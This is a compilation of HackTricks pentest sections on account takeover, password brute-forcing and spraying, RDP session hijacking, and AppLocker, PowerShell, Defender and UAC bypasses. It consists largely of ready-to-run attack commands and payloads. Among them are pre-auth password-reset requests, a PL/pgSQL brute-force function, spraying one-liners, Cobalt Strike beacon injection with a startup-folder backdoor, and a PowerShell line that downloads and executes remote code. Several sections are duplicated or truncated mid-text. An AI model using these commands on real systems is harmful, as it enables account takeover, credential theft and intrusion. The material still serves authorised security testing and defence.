Some implementations expose a password change action that calls the password-change routine with skipOldPwdCheck=true and does not verify any reset token or ownership. If the endpoint accepts an action parameter like change_password and a username/new password in the request body, an attacker can reset arbitrary accounts pre-auth. Vulnerable pattern (PHP): ```php // hub/rpwd.php RequestHandler::validateCSRFToken(); $RP = new RecoverPwd(); $RP->process($_REQUEST, $_POST); // modules/Users/RecoverPwd.php if ($request['action'] == 'change_password') { $body = $this->displayChangePwd($smarty, $post['user_name'], $post['confirm_new_password']); } public function displayChangePwd($smarty, $username, $newpwd) { $current_user = CRMEntity::getInstance('Users'); $current_user->id = $current_user->retrieve_user_id($username); // ... criteria checks omitted ... $current_user->change_password('oldpwd', $_POST['confirm_new_password'], true, true); // skipOldPwdCheck=true emptyUserAuthtokenKey($this->user_auth_token_type, $current_user->id); } ``` Exploitation request (concept): ```http POST /hub/rpwd.php HTTP/1.1 Content-Type: application/x-www-form-urlencoded …
```

> Source: HackTricks

---

## Registration-as-Password-Reset (Upsert on Existing Email)

Some applications implement the signup handler as an upsert. If the email already exists, the handler silently updates the user record instead of rejecting the request. When the registration endpoint accepts a minimal JSON body with an existing email and a new password, it effectively becomes a pre-auth password reset without any ownership verification allowing full account takeover. Pre-auth ATO PoC (overwriting an existing user's password):

```http
POST /parents/application/v4/admin/doRegistrationEntries HTTP/1.1 Host: www.target.tld Content-Type: application/json {"email":"victim@example.com","password":"New@12345"}
```

> Source: HackTricks

---

## PL/pgSQL Password Bruteforce

**Find [more information about these attack in the original paper](http://www.leidecker.info/pgshell/Having_Fun_With_PostgreSQL.txt)**. PL/pgSQL is PostgreSQL's procedural SQL language and supports variables, control structures, errors, and functions invoked from SQL or triggers. You can abuse this language in order to ask PostgreSQL to brute-force the users credentials, but it must exist on the database. You can verify it's existence using:

```sql
SELECT lanname,lanacl FROM pg_language WHERE lanname = 'plpgsql'; lanname | lanacl ---------+--------- plpgsql |
```

PL/pgSQL is installed by default and `PUBLIC` normally has `USAGE` on the language, but creating a function also requires `CREATE` on the target schema. PostgreSQL 15 and later no longer grant every user `CREATE` on the `public` schema in newly created databases, so verify both language and schema ACLs.

```sql
REVOKE ALL PRIVILEGES ON LANGUAGE plpgsql FROM PUBLIC;
```

In that case, our previous query would output different results:

```sql
SELECT lanname,lanacl FROM pg_language WHERE lanname = 'plpgsql'; lanname | lanacl ---------+----------------- plpgsql | {admin=U/admin}
```

Note that for the following script to work …

> Source: HackTricks

---

## Password Brute Force

Here how you could perform a 4 chars password bruteforce: ```sql //Create the brute-force function CREATE OR REPLACE FUNCTION brute_force(host TEXT, port TEXT, username TEXT, dbname TEXT) RETURNS TEXT AS $$ DECLARE word TEXT; BEGIN FOR a IN 65..122 LOOP FOR b IN 65..122 LOOP FOR c IN 65..122 LOOP FOR d IN 65..122 LOOP BEGIN word := chr(a) || chr(b) || chr(c) || chr(d); PERFORM(SELECT * FROM dblink(' host=' || host || ' port=' || port || ' dbname=' || dbname || ' user=' || username || ' password=' || word, 'SELECT 1') RETURNS (i INT)); RETURN word; EXCEPTION WHEN sqlclient_unable_to_establish_sqlconnection THEN -- do nothing END; END LOOP; END LOOP; END LOOP; END LOOP; RETURN NULL; END; $$ LANGUAGE 'plpgsql'; //Call the function select brute_force('127.0.0.1', '5432', 'postgres', 'postgres'); ``` _Note that even brute-forcing 4 characters may take several minutes._ You could also **download a wordlist** and try only those passwords (dictionary attack): ```sql //Create the function CREATE OR REPLACE FUNCTION brute_force(host TEXT, port TEXT, username TEXT, dbname TEXT) RETURNS TEXT AS $$ BEGIN FOR word IN (SELECT word FROM dblink('host=1.2.3.4 user=name password=qwerty …
```

> Source: HackTricks

---

## **Password Spraying**

Once you have found several **valid usernames** you can try the most **common passwords** (keep in mind the password policy of the environment) with each of the discovered users.\ By **default** the **minimum** **password** **length** is **7**. Lists of common usernames could also be useful: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames) Notice that you **could lockout some accounts if you try several wrong passwords** (by default more than 10).

> Source: HackTricks

---

## Exploitation from Linux (or all)

- Using **crackmapexec:** ```bash crackmapexec smb <IP> -u users.txt -p passwords.txt # Local Auth Spray (once you found some local admin pass or hash) ## --local-auth flag indicate to only try 1 time per machine crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep + ``` - Using **NetExec (CME successor)** for targeted, low-noise spraying across SMB/WinRM: ```bash # Optional: generate a hosts entry to ensure Kerberos FQDN resolution netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts # Spray a single candidate password against harvested users over SMB netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \ --continue-on-success --no-bruteforce --shares # Validate a hit over WinRM (or use SMB exec methods) netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami" # Tip: sync your clock before Kerberos-based auth to avoid skew issues sudo ntpdate <DC_FQDN> ``` - Using [**kerbrute**](https://github.com/ropnop/kerbrute) (Go) ```bash # Password Spraying ./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123 # Brute-Force …
```

> Source: HackTricks

---

## From Windows

- With [Rubeus](https://github.com/Zer1t0/Rubeus) version with brute module:

```bash
# with a list of users .\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file> # check passwords for all users in current domain .\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- With [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (It can generate users from the domain by default and it will get the password policy from the domain and limit tries according to it):

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- With [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

> Source: HackTricks

---

## Get password policy

If you have some user credentials or a shell as a domain user you can **get the password policy with**:

```bash
# From Linux crackmapexec <IP> -u 'user' -p 'password' --pass-pol enum4linux -u 'username' -p 'password' -P <IP> rpcclient -U "" -N 10.10.10.10; rpcclient $>querydominfo ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength # From Windows net accounts (Get-DomainPolicy)."SystemAccess" #From powerview
```

> Source: HackTricks

---

## Brute Force

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

> Source: HackTricks

---

## Kerberos pre-auth spraying with LDAP targeting and PSO-aware throttling (SpearSpray)

Kerberos pre-auth–based spraying reduces noise vs SMB/NTLM/LDAP bind attempts and aligns better with AD lockout policies. SpearSpray couples LDAP-driven targeting, a pattern engine, and policy awareness (domain policy + PSOs + badPwdCount buffer) to spray precisely and safely. It can also tag compromised principals in Neo4j for BloodHound pathing. Key ideas: - LDAP user discovery with paging and LDAPS support, optionally using custom LDAP filters. - Domain lockout policy + PSO-aware filtering to leave a configurable attempt buffer (threshold) and avoid locking users. - Kerberos pre-auth validation using fast gssapi bindings (generates 4768/4771 on DCs instead of 4625). - Pattern-based, per-user password generation using variables like names and temporal values derived from each user’s pwdLastSet. - Throughput control with threads, jitter, and max requests per second. - Optional Neo4j integration to mark owned users for BloodHound. Basic usage and discovery: ```bash # List available pattern variables spearspray -l # Basic run (LDAP bind over TCP/389) spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local # LDAPS (TCP/636) spearspray -u pentester -p …
```

> Source: HackTricks

---

## Microsoft 365 / Entra ID

For cloud spraying, first identify whether the tenant is **managed**, **federated**, or **hybrid**, because the endpoint and the lockout behavior can differ from on-prem AD. In Microsoft Entra, **Smart Lockout** changes how repeated guesses consume the lockout budget: - Repeating the **same bad password** doesn't keep incrementing the lockout counter, but trying **new candidates** does. - **Familiar** and **unfamiliar** locations have **separate** counters. - Tenants using **pass-through authentication (PTA)** don't benefit from the bad-password hash tracking, so treat them more like classic lockout-sensitive targets. In practice, spray **one password per round**, keep enough spacing between rounds, and prefer tooling that can discover the tenant's actual auth flow before sending guesses. - With [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray), you can recon the tenant, discover the `token_endpoint`, spray `msol`/`adfs`/`owa`/`okta`, and rotate traffic through multiple egress IPs: ```bash # Enumerate tenant info, autodiscover, and the token endpoint trevorspray --recon corp.com # Spray against the discovered token endpoint with delay/jitter trevorspray -u …
```

> Source: HackTricks

---

## RDP Process Injection

If the **external group** has **RDP access** to a **computer** in the current domain, an attacker who compromises that computer can wait for a member of the group to connect. Once the user connects through RDP, the **attacker can pivot to that user's session** and abuse the user's permissions in the external domain. ```bash # Supposing the group "External Users" has RDP access in the current domain ## Find which computers they can access ## The easiest way would be with bloodhound, but you could also run: Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName #or Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName # Then, compromise the listed machines, and wait til someone from the external domain logs in: net logons Logged on users at \\localhost: EXT\super.admin # With cobalt strike you could just inject a beacon inside of the RDP process beacon> ps PID PPID Name Arch Session User --- ---- ---- ---- ------- ----- ... 4960 1012 rdpclip.exe x64 3 EXT\super.admin beacon> inject 4960 x64 tcp-local ## From that beacon you can just run powerview modules interacting with the …
```

> Source: HackTricks

---

## RDPInception

If a user access via **RDP into a machine** where an **attacker** is **waiting** for him, the attacker will be able to **inject a beacon in the RDP session of the user** and if the **victim mounted his drive** when accessing via RDP, the **attacker could access it**. In this case you could just **compromise** the **victims** **original computer** by writing a **backdoor** in the **statup folder**. ```bash # Wait til someone logs in: net logons Logged on users at \\localhost: EXT\super.admin # With cobalt strike you could just inject a beacon inside of the RDP process beacon> ps PID PPID Name Arch Session User --- ---- ---- ---- ------- ----- ... 4960 1012 rdpclip.exe x64 3 EXT\super.admin beacon> inject 4960 x64 tcp-local # There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP. ## \\tsclient\c is the C: drive on the origin machine of the RDP session beacon> ls \\tsclient\c Size Type Last Modified Name ---- ---- ------------- ---- dir 02/10/2021 04:11:30 $Recycle.Bin dir 02/10/2021 03:23:44 Boot dir 02/20/2021 10:15:23 Config.Msi dir 10/18/2016 01:59:39 Documents and Settings [...] # Upload backdoor to startup folder beacon> cd …
```

> Source: HackTricks

---

## Scheduled Tasks As Logged-On User

If you are **local admin** and the target user is **currently logged on**, Task Scheduler can start code **as that user without their password**. This turns the victim's existing logon session into an execution primitive:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt" schtasks /run /S <HOST> /TN "Updater"
```

Notes: - If the user is **not logged on**, Windows usually requires the password to create a task that runs as them. - If the user **is logged on**, the task can reuse the existing logon context. - This is a practical way to execute GUI actions or launch binaries inside the victim session without touching LSASS.

> Source: HackTricks

---

## Shadow RDP

If you are **local admin** on a host where the victim already has an **active RDP session**, you may be able to **view/control that desktop without stealing the password or dumping LSASS**. This depends on the **Remote Desktop Services shadowing** policy stored in:

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Interesting values: - `0`: Disabled - `1`: `EnableInputNotify` (control, user approval required) - `2`: `EnableInputNoNotify` (control, **no user approval**) - `3`: `EnableNoInputNotify` (view-only, user approval required) - `4`: `EnableNoInputNoNotify` (view-only, **no user approval**)

```cmd
:: Check the policy reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow :: Enable interaction without consent reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f :: Enumerate sessions and shadow the target one quser /server:<HOST> mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

This is especially useful when a privileged user connected over RDP left an unlocked desktop, KeePass session, MMC console, browser session, or admin shell open.

> Source: HackTricks

---

## AppLocker Policy

An application whitelist is a list of approved software applications or executables that are allowed to be present and run on a system. The goal is to protect the environment from harmful malware and unapproved software that does not align with the specific business needs of an organization. [AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) is Microsoft's **application whitelisting solution** and gives system administrators control over **which applications and files users can run**. It provides **granular control** over executables, scripts, Windows installer files, DLLs, packaged apps, and packed app installers.\ It is common for organizations to **block cmd.exe and PowerShell.exe** and write access to certain directories, **but this can all be bypassed**.

> Source: HackTricks

---

## Bypass

- Useful **Writable folders** to bypass AppLocker Policy: If AppLocker is allowing to execute anything inside `C:\Windows\System32` or `C:\Windows` there are **writable folders** you can use to **bypass this**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys C:\Windows\System32\spool\drivers\color C:\Windows\Tasks C:\windows\tracing
```

- Commonly **trusted** [**"LOLBAS's"**](https://lolbas-project.github.io/) binaries can be also useful to bypass AppLocker. - **Poorly written rules could also be bypassed** - For example, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, you can create a **folder called `allowed`** anywhere and it will be allowed. - Organizations also often focus on **blocking the `%System32%\WindowsPowerShell\v1.0\powershell.exe` executable**, but forget about the **other** [**PowerShell executable locations**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations) such as `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` or `PowerShell_ISE.exe`. - **DLL enforcement very rarely enabled** due to the additional load it can put on a system, and the amount of testing required to ensure nothing will break. So using …

> Source: HackTricks

---

## Check

Check which files/extensions are blacklisted/whitelisted: ```bash Get-ApplockerPolicy -Effective -xml Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections $a = Get-ApplockerPolicy -effective $a.rulecollections ``` `Test-AppLockerPolicy` evaluates candidate files for a specific identity against an AppLocker policy. Test the account whose token will execute the payload because rules can target users or groups; `Get-AppLockerFileInformation` is also useful to inspect the path, hash, and publisher metadata on which rules may match. ```powershell $policy = Get-AppLockerPolicy -Effective $user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List ``` This registry path contains the configurations and policies applied by AppLocker, providing a way to review the current set of rules enforced on the system: - `HKLM\Software\Policies\Microsoft\Windows\SrpV2`Check which files/extensions are blacklisted/whitelisted: ```bash Get-ApplockerPolicy -Effective -xml Get-AppLockerPolicy -Effective | select …
```

> Source: HackTricks

---

## LSA secrets

LSA could save in disk some credentials: - Password of the computer account of the Active Directory (unreachable domain controller). - Passwords of the accounts of Windows services - Passwords for scheduled tasks - More (password of IIS applications...)

> Source: HackTricks

---

## Local Security Authority (LSA) - LSASS

The **credentials** (hashed) are **saved** in the **memory** of this subsystem for Single Sign-On reasons.\ **LSA** administrates the local **security policy** (password policy, users permissions...), **authentication**, **access tokens**...\ LSA will be the one that will **check** for provided credentials inside the **SAM** file (for a local login) and **talk** with the **domain controller** to authenticate a domain user. The **credentials** are **saved** inside the **process LSASS**: Kerberos tickets, hashes NT and LM, easily decrypted passwords.

> Source: HackTricks

---

## NTDS.dit

It is the database of the Active Directory. It is only present in Domain Controllers.

> Source: HackTricks

---

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) is an Antivirus that is available in Windows 10 and Windows 11, and in versions of Windows Server. It **blocks** common pentesting tools such as **`WinPEAS`**. However, there are ways to **bypass these protections**.

> Source: HackTricks

---

## Check

To check the **status** of **Defender** you can execute the PS cmdlet **`Get-MpComputerStatus`** (check the value of **`RealTimeProtectionEnabled`** to know if it's active): <pre class="language-powershell">PS C:\> Get-MpComputerStatus [...] AntispywareEnabled : True AntispywareSignatureAge : 1 AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM AntispywareSignatureVersion : 1.323.392.0 AntivirusEnabled : True [...] NISEnabled : False NISEngineVersion : 0.0.0.0 [...] RealTimeProtectionEnabled : True RealTimeScanDirection : 0 PSComputerName : </pre> To enumerate it you could also run:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List wmic /namespace:\\root\securitycenter2 path antivirusproduct sc query windefend #Delete all rules of Defender (useful for machines without internet access) "C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

> Source: HackTricks

---

## Encrypted File System (EFS)

EFS secures files through encryption, utilizing a **symmetric key** known as the **File Encryption Key (FEK)**. This key is encrypted with the user's **public key** and stored within the encrypted file's $EFS **alternative data stream**. When decryption is needed, the corresponding **private key** of the user's digital certificate is used to decrypt the FEK from the $EFS stream. More details can be found [here](https://en.wikipedia.org/wiki/Encrypting_File_System). **Decryption scenarios without user initiation** include: - When files or folders are moved to a non-EFS file system, like [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), they are automatically decrypted. - Encrypted files sent over the network via SMB/CIFS protocol are decrypted prior to transmission. This encryption method allows **transparent access** to encrypted files for the owner. However, simply changing the owner's password and logging in will not permit decryption. **Key Takeaways**: - EFS uses a symmetric FEK, encrypted with the user's public key. - Decryption employs the user's private key to access the FEK. - Automatic decryption occurs under specific conditions, like copying to FAT32 or …

> Source: HackTricks

---

## Check EFS info

Check if a **user** has **used** this **service** checking if this path exists:`C:\users\<username>\appdata\roaming\Microsoft\Protect` Check **who** has **access** to the file using cipher /c \<file>\ You can also use `cipher /e` and `cipher /d` inside a folder to **encrypt** and **decrypt** all the files

> Source: HackTricks

---

## Being Authority System

This approach requires the **victim user** to be **running** a **process** on the host. If so, from a `meterpreter` session you can impersonate the user's process token (`impersonate_token` from `incognito`). Alternatively, you can `migrate` into the user's process.This way requires the **victim user** to be **running** a **process** inside the host. If that is the case, using a `meterpreter` sessions you can impersonate the token of the process of the user (`impersonate_token` from `incognito`). Or you could just `migrate` to process of the user.

> Source: HackTricks

---

## Knowing the User's Password

Mimikatz can import the user's certificate and private key, then use them to decrypt EFS-protected files.

> Source: HackTricks

---

## Group Managed Service Accounts (gMSA)

Microsoft developed **Group Managed Service Accounts (gMSA)** to simplify the management of service accounts in IT infrastructures. Unlike traditional service accounts that often have the "**Password never expire**" setting enabled, gMSAs offer a more secure and manageable solution: - **Automatic Password Management**: gMSAs use a complex, 240-character password that automatically changes according to domain or computer policy. This process is handled by Microsoft's Key Distribution Service (KDC), eliminating the need for manual password updates. - **Enhanced Security**: These accounts are immune to lockouts and cannot be used for interactive logins, enhancing their security. - **Multiple Host Support**: gMSAs can be shared across multiple hosts, making them ideal for services running on multiple servers. - **Scheduled Task Capability**: Unlike managed service accounts, gMSAs support running scheduled tasks. - **Simplified SPN Management**: The system automatically updates the Service Principal Name (SPN) when there are changes to the computer's sAMaccount details or DNS name, simplifying SPN management. The passwords for gMSAs are stored in the LDAP property …

> Source: HackTricks

---

## LAPS

Distinguish **legacy Microsoft LAPS** from the native **Windows LAPS** implementation during enumeration. Windows LAPS shipped in the April 11, 2023 Windows updates and can back up a managed local administrator password to **Windows Server Active Directory** or **Microsoft Entra ID**. In AD-backed deployments it can additionally encrypt passwords, retain encrypted password history, and manage a domain controller's DSRM password. The downloadable legacy MSI is deprecated on newer Windows versions, although Windows LAPS can operate in legacy-emulation mode. Because legacy Microsoft LAPS and Windows LAPS are separate implementations, identify which one is deployed before applying attribute- or cmdlet-specific attacks. The linked page covers discovery, ACL enumeration, retrieval, expiration manipulation, and offline recovery without duplicating those procedures here.The **Local Administrator Password Solution (LAPS)**, available for download from [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), enables the management of local Administrator passwords. These passwords, which are **randomized**, unique, and **regularly changed**, are stored centrally in Active …

> Source: HackTricks

---

## PS Constrained Language Mode

PowerShell [**Constrained Language Mode**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **locks down many of the features** needed to use PowerShell effectively, such as blocking COM objects, only allowing approved .NET types, XAML-based workflows, PowerShell classes, and more.

> Source: HackTricks

---

## Bypass

```bash
#Easy bypass Powershell -version 2
```

In current Windows that Bypass won't work but you can use[ **PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\ **To compile it you may need** **to** _**Add a Reference**_ -> _Browse_ ->_Browse_ -> add `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` and **change the project to .Net4.5**.

```bash
#Easy bypass Powershell -version 2
```

On current Windows versions that bypass no longer works, but you can use [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\ **To compile it you may need** **to** _**Add a Reference**_ -> _Browse_ ->_Browse_ -> add `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` and **change the project to .Net4.5**.

> Source: HackTricks

---

## Direct bypass:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

> Source: HackTricks

---

## PS Execution Policy

By default it is set to **restricted.** Main ways to bypass this policy:

```bash
1º Just copy and paste inside the interactive PS console 2º Read en Exec Get-Content .runme.ps1 | PowerShell.exe -noprofile - 3º Read and Exec Get-Content .runme.ps1 | Invoke-Expression 4º Use other execution policy PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1 5º Change users execution policy Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted 6º Change execution policy for this session Set-ExecutionPolicy Bypass -Scope Process 7º Download and execute: powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')" 8º Use command switch Powershell -command "Write-Host 'My voice is my passport, verify me.'" 9º Use EncodeCommand $command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

More can be found [here](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)

> Source: HackTricks

---

## Security Support Provider Interface (SSPI)

Is the API that can be use to authenticate users. The SSPI will be in charge of finding the adequate protocol for two machines that want to communicate. The preferred method for this is Kerberos. Then the SSPI will negotiate which authentication protocol will be used, these authentication protocols are called Security Support Provider (SSP), are located inside each Windows machine in the form of a DLL and both machines must support the same to be able to communicate.Is the API that can be use to authenticate users. SSPI selects an appropriate authentication protocol for two communicating machines, preferring Kerberos when available. These protocols are implemented by Security Support Providers (SSPs), which are installed as DLLs on Windows; both peers must support the negotiated provider.

> Source: HackTricks

---

## Main SSPs

- **Kerberos**: The preferred one - %windir%\Windows\System32\kerberos.dll - **NTLMv1** and **NTLMv2**: Compatibility reasons - %windir%\Windows\System32\msv1_0.dll - **Digest**: Web servers and LDAP, password in form of a MD5 hash - %windir%\Windows\System32\Wdigest.dll - **Schannel**: SSL and TLS - %windir%\Windows\System32\Schannel.dll - **Negotiate**: It is used to negotiate the protocol to use (Kerberos or NTLM being Kerberos the default one) - %windir%\Windows\System32\lsasrv.dll

> Source: HackTricks

---

## Knowing the user's password

Mimikatz documents how to import the user's certificate/private key material and decrypt EFS-protected files when the password is known.

> Source: HackTricks

---

## Ask for 'full computer access' to a user

```powershell
hostname | Set-Clipboard Enable-PSRemoting -SkipNetworkProfileCheck -Force cd C:\Users\hacedorderanas\Desktop New-PSSession -Name "Case ID: 1527846" -ComputerName hostname Enter-PSSession -ComputerName hostname
```

> Source: HackTricks

---

## Autoadminlogon

To configure Windows to automatically log on a specific user at startup, set the **`AutoAdminLogon` registry key**. This is useful for kiosk environments or for testing purposes. Use this only on secure systems, as it exposes the password in the registry. Set the following keys using the Registry Editor or `reg add`: - `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`: - `AutoAdminLogon` = 1 - `DefaultUsername` = username - `DefaultPassword` = password To revert to normal logon behavior, set `AutoAdminLogon` to 0.

> Source: HackTricks

---

## UAC — Note

**User Account Control is not a security boundary.** Therefore, standard users cannot break out of their accounts and gain administrator rights without a local privilege escalation exploit.

> Source: HackTricks

---

## Policies for installing software on Windows

The **local security policies** ("secpol.msc" on most systems) are configured by default to **prevent non-admin users from performing software installations**. This means that even if a non-admin user can download the installer for your software, they won't be able to run it without an admin account.

> Source: HackTricks

---

## Registry Keys to Force UAC to Ask for Elevation

As a standard user with no admin rights, you can make sure the "standard" account is **prompted for credentials by UAC** when it attempts to perform certain actions. This action would require modifying certain **registry keys**, for which you need admin permissions, unless there is a **UAC bypass**, or the attacker is already logged as admin. Even if the user is in the **Administrators** group, these changes force the user to **re-enter their account credentials** in order to perform administrative actions. **In practice this is only useful once you already have an elevated token, a UAC bypass, or a misconfiguration that lets you change these keys; otherwise the registry write itself is blocked.** The registry keys and entries that you must change are the following (with their default values in parentheses): - `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`: - `ConsentPromptBehaviorUser` = 1 (3) - `ConsentPromptBehaviorAdmin` = 1 (5) - `PromptOnSecureDesktop` = 1 (1) This can also be done manually through the Local Security Policy tool. Once changed, administrative operations prompt the user to re-enter their credentials.

> Source: HackTricks

---

## UAC Privileges

- Internet Explorer Protected Mode uses integrity checks to prevent high-integrity-level processes (like web browsers) from accessing low-integrity-level data (like the temporary Internet files folder). This is done by running the browser with a low-integrity token. When the browser attempts to access data stored in the low-integrity zone, the operating system checks the integrity level of the process and allows access accordingly. This feature helps prevent remote code execution attacks from gaining access to sensitive data on the system. - When a user logs on to Windows, the system creates an access token that contains a list of the user's privileges. Privileges are defined as the combination of a user's rights and capabilities. The token also contains a list of the user's credentials, which are credentials that are used to authenticate the user to the computer and to resources on the network.

> Source: HackTricks

---

## UAC bypass

> [!TIP] > Note that if you have graphical access to the victim, UAC bypass is straight forward as you can simply click on "Yes" when the UAC prompt appears The UAC bypass is needed in the following situation: **the UAC is activated, your process is running in a medium integrity context, and your user belongs to the administrators group**. It is important to mention that it is **much harder to bypass the UAC if it is in the highest security level (Always) than if it is in any of the other levels (Default).**

> Source: HackTricks

---

## **Very** Basic UAC "bypass" (full file system access)

If you have a shell with a user that is inside the Administrators group you can **mount the C$** shared via SMB (file system) local in a new disk and you will have **access to everything inside the file system** (even Administrator home folder). > [!WARNING] > **Looks like this trick isn't working anymore**

```bash
net use Z: \\127.0.0.1\c$ cd C$ #Or you could just access it: dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

> Source: HackTricks

---

## Always Notify-capable WNF/UIAccess chains (UACME 3.7.1)

`Always Notify` does not eliminate every UAC bypass. UACME 3.7.1 implements three new x64 methods that combine user-controlled environment/protocol state with elevated scheduled-task or UIAccess behavior, and marks all of them `AlwaysNotify compatible`: - **83 — UnifiedConsent:** redirect `SystemRoot` so the WNF-triggered `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` makes elevated `taskhostw.exe` side-load `unifiedconsent.dll`. UACME tracks it from Windows 10 build 19041. - **84 — TabTip:** use the same environment-variable primitive against UIAccess `TabTip.exe`, which loads `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll`, or `rsaenh.dll` depending on the build, then pivot from the resulting high-integrity UIAccess context. UACME tracks it from Windows 8.1 / Server 2016. - **85 — Narrator:** hijack the per-user `feedback-hub` protocol, drive Narrator with `Alt+CapsLock+F`, then launch a writable copy of `osk.exe` that side-loads `OskSupport.dll`. This requires an interactive desktop and is tracked from Windows 10 1809 / Server 2019. After building the payload units and Akagi as documented by UACME, invoke the matching method number (the …

> Source: HackTricks

---

## Another UAC bypass technique

Consists on watching if an **autoElevated binary** tries to **read** from the **registry** the **name/path** of a **binary** or **command** to be **executed** (this is more interesting if the binary searches this information inside the **HKCU**).

> Source: HackTricks

---

## Elevated COM interfaces (`ICMLuaUtil` / `CMSTPLUA`)

Auto-elevated COM objects remain a practical UAC surface on modern builds. `ICMLuaUtil` is still tracked by UACME as working on current Windows branches, and offensive tooling keeps adapting `CMSTPLUA` by combining an interactive desktop process, 64-bit execution, and sometimes PEB/process masquerading before invoking the COM Elevation Moniker. Practical tips: - Prefer a **64-bit** process in the user's **interactive session** (commonly `explorer.exe` or a child of it). - If a raw shell fails, retry from a BOF / UACME implementation instead of a naive `CreateProcess` wrapper. - Expect child execution to occur in a **separate elevated process**; many BOFs do not elevate the current beacon in-place.

> Source: HackTricks

---

## Fast triage from a medium-integrity shell

Before trying a bypass, confirm you are in the right scenario and map the host build to known working methods:

```powershell
whoami /groups reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR" schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Practical notes: - If `EnableLUA=0`, you do not need a bypass: any admin token can request high integrity directly. - `ConsentPromptBehaviorAdmin=2` or `5` is the common scenario for auto-elevate / COM-based bypasses. - `Always Notify` raises the bar, but you should still test the exact build instead of assuming failure: UACME still tracks some `AlwaysNotify compatible` methods on modern Windows builds.

> Source: HackTricks

---

## Newer research worth checking separately

